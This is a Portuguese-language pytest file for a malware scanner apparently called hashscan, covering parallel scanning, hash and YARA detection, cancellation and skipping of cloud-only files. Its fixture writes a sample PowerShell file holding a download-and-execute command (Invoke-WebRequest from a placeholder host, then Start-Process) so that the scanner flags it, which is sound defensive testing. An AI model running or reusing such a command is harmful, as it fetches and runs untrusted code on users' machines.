import hashlib
import threading

import pytest

from hashscan.cli import main
from hashscan.db import HashDB
from hashscan.parallel import mode_settings, scan_parallel, set_priority
from hashscan.scanner import scan
from hashscan.yara_engine import YaraEngine


@pytest.fixture
def pasta(tmp_path):
    p = tmp_path / "p"
    (p / "sub").mkdir(parents=True)
    for i in range(60):
        (p / "sub" / f"f{i}.txt").write_text(f"arquivo {i}")
    (p / "baixa.ps1").write_text("Invoke-WebRequest https://e.invalid/a -OutFile a.exe\nStart-Process a.exe")
    (p / "plantado.bin").write_bytes(b"conteudo plantado")
    db = tmp_path / "h.db"
    with HashDB(db) as h:
        h.add_many([hashlib.sha256(b"conteudo plantado").hexdigest()], "teste")
    return p, db


def test_modos():
    assert mode_settings("suave", cpu=8) == (1, "low")
    assert mode_settings("equilibrado", cpu=8) == (4, "below")
    assert mode_settings("rapido", cpu=8) == (7, "normal")
    assert mode_settings("rapido", cpu=1) == (1, "normal")
    with pytest.raises(ValueError):
        mode_settings("turbo")


@pytest.mark.parametrize("workers,priority", [(1, "low"), (3, "normal")])
def test_paralelo_igual_ao_sequencial(pasta, workers, priority):
    p, db = pasta
    with HashDB(db) as h:
        seq = scan(p, hash_db=h, yara=YaraEngine())
    par = scan_parallel(p, workers=workers, priority=priority, db_path=db)
    assert [(f.path, f.sha256, f.findings) for f in par.files] == \
           sorted([(f.path, f.sha256, f.findings) for f in seq.files])
    assert sorted(f.path.rsplit("/", 1)[-1].rsplit("\\", 1)[-1] for f in par.flagged) == \
        ["baixa.ps1", "plantado.bin"]
    assert par.cancelled is False


def test_parar_devolve_parcial(pasta, monkeypatch):
    import hashscan.parallel as par
    monkeypatch.setattr(par, "BATCH_FILES", 4)
    p, db = pasta
    stop = threading.Event()
    vistos = []

    def on_file(r):
        vistos.append(r)
        stop.set()

    rep = scan_parallel(p, workers=1, db_path=db, on_file=on_file, stop=stop)
    assert rep.cancelled is True
    assert 1 <= len(rep.files) < 62


def test_base_inexistente_nao_quebra(pasta, tmp_path):
    p, _ = pasta
    rep = scan_parallel(p, workers=2, db_path=tmp_path / "nao-existe.db")
    assert len(rep.flagged) == 1  # só o YARA


def test_prioridade_nao_quebra():
    set_priority("normal")  # não muda nada; só garante que não levanta erro


def test_cli_modo(pasta, capsys):
    p, db = pasta
    assert main(["scan", str(p), "--modo", "suave", "--db", str(db), "-q"]) == 1
    assert main(["scan", str(p), "-j", "2", "--db", str(db), "-q"]) == 1
    assert "62 arquivo(s)" in capsys.readouterr().err


def test_onze_processos_terminam_e_nao_sobram(pasta):
    import multiprocessing
    p, db = pasta
    eventos = []
    rep = scan_parallel(p, workers=11, db_path=db, on_progress=eventos.append)
    assert len(rep.files) == 62 and rep.cancelled is False
    assert multiprocessing.active_children() == []
    final = eventos[-1]
    assert final["listing_done"] and final["done_files"] == final["listed_files"] == 62
    assert final["in_flight_count"] == 0


def test_parar_nao_espera_arquivo_pesado(tmp_path):
    """Um arquivo lento de analisar não pode segurar o Parar."""
    import time
    regras = tmp_path / "regras"
    regras.mkdir()
    (regras / "lenta.yar").write_text('rule Lenta { strings: $r = /a[^b]{0,400}b/ condition: $r }')
    pasta = tmp_path / "p"
    pasta.mkdir()
    (pasta / "pesado.bin").write_bytes(b"a" * (150 * 1024 * 1024))
    stop = threading.Event()
    vistos = []

    def on_progress(st):
        vistos.append(st)
        if st["in_flight_count"] and not stop.is_set():
            threading.Timer(1.0, stop.set).start()

    t0 = time.monotonic()
    rep = scan_parallel(pasta, workers=1, rules_dir=regras, on_progress=on_progress, stop=stop,
                        yara_max_size=None)
    dur = time.monotonic() - t0
    assert rep.cancelled is True
    assert dur < 6, f"Parar demorou {dur:.1f} s"
    assert any(v["in_flight"] and v["in_flight"][0][0].endswith("pesado.bin") for v in vistos)


def test_arquivo_so_na_nuvem_e_pulado(tmp_path, monkeypatch):
    import os
    from hashscan import walker
    pasta = tmp_path / "p"
    pasta.mkdir()
    (pasta / "local.txt").write_text("a")
    (pasta / "nuvem.docx").write_text("b")
    real_stat = walker.Path.stat

    class FakeStat:
        def __init__(self, st, attrs):
            self._st, self.st_file_attributes = st, attrs

        def __getattr__(self, k):
            return getattr(self._st, k)

    def fake_stat(self, *a, **k):
        st = real_stat(self, *a, **k)
        return FakeStat(st, 0x00400000 if self.name == "nuvem.docx" else 0x20)

    monkeypatch.setattr(walker.Path, "stat", fake_stat)
    itens = list(walker.iter_files(pasta))
    nomes = [i.name for i in itens if isinstance(i, os.PathLike)]
    pulados = [i for i in itens if isinstance(i, walker.SkippedFile)]
    assert nomes == ["local.txt"]
    assert pulados[0].reason == "só na nuvem (não baixado)"
